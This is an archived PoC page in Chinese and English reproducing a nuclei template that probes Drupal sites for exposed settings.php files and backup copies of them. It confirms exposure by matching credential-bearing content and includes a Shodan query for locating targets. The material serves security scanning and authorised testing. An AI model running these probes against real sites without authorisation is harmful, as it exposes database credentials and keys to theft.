---
title: 'drupal-source-code-disclosure: Drupal - Source Code Disclosure'
cve: ''
severity: 中危
type: ''
vendor: drupal
product: drupal
published: '2026-01-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/drupal/drupal-source-code-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/1lAU-DJl0Gv0Q4Muqh0Et3MbnDP3BXVfkyfkwDwWsX_I3Mt3TUsdsoFrTzBwt2WdU_y69bssuhM-RjQKHLC1jXtl2TIsJwdQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/drupal/drupal-source-code-disclosure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/drupal-source-code-disclosure_28649
- https://www.drupal.org/project/drupal/issues/3205578
- https://nvd.nist.gov/vuln/detail/CVE-2024-45440
- https://www.exploit-db.com/exploits/52266
- https://www.drupal.org/sa-core-2025-008
- https://www.sentinelone.com/vulnerability-database/cve-2022-25275/
- https://github.com/advisories/GHSA-mg8j-w93w-xjgc
- https://www.drupal.org/project/drupal/issues/3457781
---

# drupal-source-code-disclosure: Drupal - Source Code Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1lAU-DJl0Gv0Q4Muqh0Et3MbnDP3BXVfkyfkwDwWsX_I3Mt3TUsdsoFrTzBwt2WdU_y69bssuhM-RjQKHLC1jXtl2TIsJwdQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：drupal
- **收录日期**：2026-01-24
- **PoC 状态**：Public

## 描述

Detected exposed Drupal source code, backup files, and sensitive configurations, potentially disclosing database credentials and API keys. This exposure revealed internal system paths and critical site metadata, increasing the risk of full system compromise.

## PoC

```yaml
id: drupal-source-code-disclosure

info:
  name: Drupal - Source Code Disclosure
  author: pussycat0x
  severity: medium
  description: |
    Detected exposed Drupal source code, backup files, and sensitive configurations, potentially disclosing database credentials and API keys. This exposure revealed internal system paths and critical site metadata, increasing the risk of full system compromise.
  reference:
    - https://www.drupal.org/docs/security-in-drupal
    - https://www.drupal.org/project/drupal/issues/3457781
  metadata:
    max-request: 8
    verified: true
    product: drupal
    vendor: drupal
    shodan-query: http.component:"drupal"
  tags: drupal,exposure,disclosure,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/sites/default/settings.php"
      - "{{BaseURL}}/sites/default/settings.php~"
      - "{{BaseURL}}/sites/default/settings.php.bak"
      - "{{BaseURL}}/sites/default/settings.php.old"
      - "{{BaseURL}}/sites/default/settings.php.orig"
      - "{{BaseURL}}/sites/default/settings.php.save"
      - "{{BaseURL}}/sites/default/settings.php.swp"
      - "{{BaseURL}}/sites/default/settings.local.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - "status_code == 200"
          - "contains_all(body, 'Drupal database driver', 'drupal_initialize_variables()', 'allow_authorize_operations')"
        condition: and
# digest: 490a004630440220156092695020733b4c9887226b6e90f24a042b266850f7e41e9b24c30b7df1600220193092157f9b71446c2152299afdd861f534f8b4cbbc0f0f9bafde795f64920a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_drupal-source-code-disclosure-drupal-source-code-disclosure.yaml`](../../pocs/2026/2026_drupal-source-code-disclosure-drupal-source-code-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/drupal/drupal-source-code-disclosure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/drupal-source-code-disclosure_28649
- https://www.drupal.org/project/drupal/issues/3205578
- https://nvd.nist.gov/vuln/detail/CVE-2024-45440
- https://www.exploit-db.com/exploits/52266
- https://www.drupal.org/sa-core-2025-008
- https://www.sentinelone.com/vulnerability-database/cve-2022-25275/
- https://github.com/advisories/GHSA-mg8j-w93w-xjgc
- https://www.drupal.org/project/drupal/issues/3457781
